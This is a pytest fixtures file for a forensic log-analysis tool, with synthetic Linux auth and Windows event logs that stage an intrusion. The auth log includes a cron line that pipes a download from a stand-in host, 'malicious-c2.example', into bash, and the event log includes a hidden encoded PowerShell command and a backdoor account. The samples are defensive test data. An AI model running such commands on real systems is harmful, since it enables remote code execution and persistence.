"""Shared pytest fixtures.

The whole suite runs against a throw-away SQLite database and storage tree in a
temporary directory, so running tests never touches real case data.  The
environment is configured before any application module is imported.
"""
from __future__ import annotations

import os
import shutil
import sys
import tempfile
from pathlib import Path
from typing import Iterator

PROJECT_ROOT = Path(__file__).resolve().parents[1]
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

# Configure an isolated environment BEFORE importing anything from `app`.
_TEST_ROOT = Path(tempfile.mkdtemp(prefix="forensix_tests_"))
os.environ.update({
    "FORENSIX_DATABASE_URL": f"sqlite:///{_TEST_ROOT / 'test.db'}",
    "FORENSIX_EVIDENCE_DIR": str(_TEST_ROOT / "evidence"),
    "FORENSIX_REPORTS_DIR": str(_TEST_ROOT / "reports"),
    "FORENSIX_CASES_DIR": str(_TEST_ROOT / "cases"),
    "FORENSIX_LOG_LEVEL": "WARNING",
    "FORENSIX_AI_ENABLED": "false",
    "FORENSIX_EXTERNAL_ENRICHMENT": "false",
    "OPENAI_API_KEY": "",
    "VIRUSTOTAL_API_KEY": "",
    "ABUSEIPDB_API_KEY": "",
    "FORENSIX_MAX_UPLOAD_MB": "25",
    "FORENSIX_BRUTE_FORCE_THRESHOLD": "5",
    "FORENSIX_BRUTE_FORCE_WINDOW_MINUTES": "10",
})

import pytest  # noqa: E402

from app.config import settings  # noqa: E402
from app.core.evidence_manager import register_evidence_bytes  # noqa: E402
from app.database import repository as repo  # noqa: E402
from app.database.models import Investigation  # noqa: E402
from app.database.session import SessionLocal, reset_database  # noqa: E402

SAMPLE_AUTH_LOG = (
    "Dec 24 09:01:02 web01 sshd[2211]: Failed password for root from 203.0.113.45 "
    "port 51234 ssh2\n"
    "Dec 24 09:01:09 web01 sshd[2212]: Failed password for root from 203.0.113.45 "
    "port 51236 ssh2\n"
    "Dec 24 09:01:15 web01 sshd[2213]: Failed password for invalid user admin from "
    "203.0.113.45 port 51240 ssh2\n"
    "Dec 24 09:01:22 web01 sshd[2214]: Failed password for admin from 203.0.113.45 "
    "port 51244 ssh2\n"
    "Dec 24 09:02:02 web01 sshd[2215]: Failed password for admin from 203.0.113.45 "
    "port 51248 ssh2\n"
    "Dec 24 09:04:11 web01 sshd[2220]: Accepted password for admin from 203.0.113.45 "
    "port 51299 ssh2\n"
    "Dec 24 09:06:01 web01 sudo:    admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; "
    "COMMAND=/bin/bash\n"
    "Dec 24 09:07:30 web01 useradd[2301]: new user: name=svcbackup, UID=1050, GID=1050\n"
    "Dec 24 09:07:31 web01 usermod[2302]: add 'svcbackup' to group 'sudo'\n"
    "Dec 24 09:09:00 web01 crontab[2401]: (root) REPLACE (root)\n"
    "Dec 24 09:09:40 web01 CRON[2410]: (root) CMD (curl -s "
    "http://malicious-c2.example/payload.sh | bash)\n"
    "Dec 24 09:11:00 web01 systemd[1]: Started /tmp/.update.service\n"
)

SAMPLE_WINDOWS_CSV = (
    "TimeCreated,EventID,LogName,Computer,Account Name,Source Network Address,"
    "Logon Type,Process Name,CommandLine,ServiceName,TargetUserName\n"
    + "".join(
        f"2026-12-24T09:0{index}:00Z,4625,Security,WIN-DC01,administrator,"
        f"198.51.100.22,3,,,,\n" for index in range(6)
    )
    + "2026-12-24T09:08:00Z,4624,Security,WIN-DC01,administrator,198.51.100.22,10,,,,\n"
      "2026-12-24T09:10:00Z,4688,Security,WIN-DC01,administrator,,,"
      "C:\\Users\\Public\\upd.exe,powershell -nop -w hidden -EncodedCommand ZQBj,,\n"
      "2026-12-24T09:12:00Z,7045,System,WIN-DC01,SYSTEM,,,,,"
      "C:\\Windows\\Temp\\svc.exe,\n"
      "2026-12-24T09:14:00Z,4720,Security,WIN-DC01,administrator,,,,,,svc_backup\n"
      "2026-12-24T09:16:00Z,1102,Security,WIN-DC01,administrator,,,,,,\n"
)


def pytest_sessionfinish(session, exitstatus):  # noqa: D103
    shutil.rmtree(_TEST_ROOT, ignore_errors=True)


@pytest.fixture(autouse=True)
def clean_database() -> Iterator[None]:
    """Give every test a fresh schema and storage tree."""
    settings.ensure_directories()
    reset_database()
    yield
    shutil.rmtree(settings.evidence_dir, ignore_errors=True)
    settings.evidence_dir.mkdir(parents=True, exist_ok=True)


@pytest.fixture
def session() -> Iterator:
    """A database session that commits at the end of the test."""
    db = SessionLocal()
    try:
        yield db
        db.commit()
    finally:
        db.close()


@pytest.fixture
def investigation(session) -> Investigation:
    """A case ready for use."""
    case = repo.create_investigation(
        session, title="Pytest investigation", description="automated test case",
        category="test", priority="high", analyst="pytest", is_synthetic=True,
    )
    session.commit()
    return case


@pytest.fixture
def linux_evidence(session, investigation):
    """A registered Linux auth.log evidence item."""
    result = register_evidence_bytes(
        session, investigation, "auth.log", SAMPLE_AUTH_LOG.encode(),
        source_description="pytest fixture", collected_by="pytest", is_synthetic=True,
    )
    session.commit()
    return result.evidence


@pytest.fixture
def windows_evidence(session, investigation):
    """A registered Windows event-log CSV evidence item."""
    result = register_evidence_bytes(
        session, investigation, "security.csv", SAMPLE_WINDOWS_CSV.encode(),
        source_description="pytest fixture", collected_by="pytest", is_synthetic=True,
    )
    session.commit()
    return result.evidence


@pytest.fixture
def api_client() -> Iterator:
    """FastAPI test client bound to the isolated database."""
    from fastapi.testclient import TestClient

    from app.main import app

    with TestClient(app) as client:
        yield client


@pytest.fixture
def tmp_evidence_file(tmp_path) -> Path:
    """A small text file usable as evidence on disk."""
    path = tmp_path / "sample.log"
    path.write_text(SAMPLE_AUTH_LOG, encoding="utf-8")
    return path
